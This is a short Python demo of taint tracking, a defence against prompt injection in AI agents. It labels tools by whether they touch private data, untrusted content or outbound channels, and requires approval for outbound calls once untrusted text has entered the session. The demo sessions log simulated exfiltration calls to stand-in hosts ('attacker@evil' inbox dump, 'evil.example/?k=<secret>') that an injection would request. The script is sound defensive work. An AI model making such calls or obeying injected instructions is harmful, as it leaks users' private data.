"""Taint tracking: a session-level defence against prompt injection.

Idea: label every tool by what it touches. Once UNTRUSTED content (a web page,
an email, an issue comment) enters the context, the session is tainted, and any
tool that can SEND data out now needs approval. That cuts one leg of the
"lethal trifecta" (private data + untrusted content + a way out) dynamically,
instead of forbidding the combination up front.
Run: python taint.py
"""
from dataclasses import dataclass, field

PRIVATE, UNTRUSTED, EXFIL = "private_data", "untrusted_input", "external_comms"

TOOLS = {
    "read_repo":    {PRIVATE},
    "read_inbox":   {PRIVATE, UNTRUSTED},     # your mail is private AND written by strangers
    "web_fetch":    {UNTRUSTED, EXFIL},       # a GET with a query string is a way out too
    "run_tests":    set(),
    "send_email":   {EXFIL},
    "post_comment": {EXFIL, UNTRUSTED},
}

def trifecta(tools: list[str]) -> set[str]:
    """Which legs does this tool set give the agent, statically?"""
    return set().union(*(TOOLS[t] for t in tools))

@dataclass
class Session:
    tools: list[str]
    tainted_by: list[str] = field(default_factory=list)
    log: list[str] = field(default_factory=list)

    def call(self, tool: str, arg: str = "") -> str:
        caps = TOOLS[tool]
        if EXFIL in caps and self.tainted_by:
            verdict = f"ASK  (context tainted by {', '.join(self.tainted_by)})"
        else:
            verdict = "allow"
        self.log.append(f"{tool:<13}{arg:<32}{verdict}")
        if verdict == "allow" and UNTRUSTED in caps:
            self.tainted_by.append(tool)      # its OUTPUT is now in the context
        return verdict

if __name__ == "__main__":
    for name, tools in {"coding agent": ["read_repo", "run_tests", "web_fetch"],
                        "email assistant": ["read_inbox", "send_email"],
                        "test runner": ["read_repo", "run_tests"]}.items():
        legs = trifecta(tools)
        flag = "LETHAL TRIFECTA" if legs >= {PRIVATE, UNTRUSTED, EXFIL} else f"{len(legs)}/3 legs"
        print(f"{name:<16} {sorted(legs)} -> {flag}")

    print("\nemail assistant, one session:")
    s = Session(["read_inbox", "send_email"])
    s.call("send_email", "to=boss 'running late'")        # clean context: fine
    s.call("read_inbox", "latest 10 messages")             # strangers' text enters
    s.call("send_email", "to=attacker@evil 'inbox dump'")  # what an injection would ask for
    for line in s.log: print("  " + line)

    print("\ncoding agent, one session:")
    s = Session(["read_repo", "run_tests", "web_fetch"])
    for t, a in [("read_repo", "src/"), ("run_tests", "pytest -q"),
                 ("web_fetch", "docs.python.org/3/library"), ("web_fetch", "evil.example/?k=<secret>")]:
        s.call(t, a)
    for line in s.log: print("  " + line)
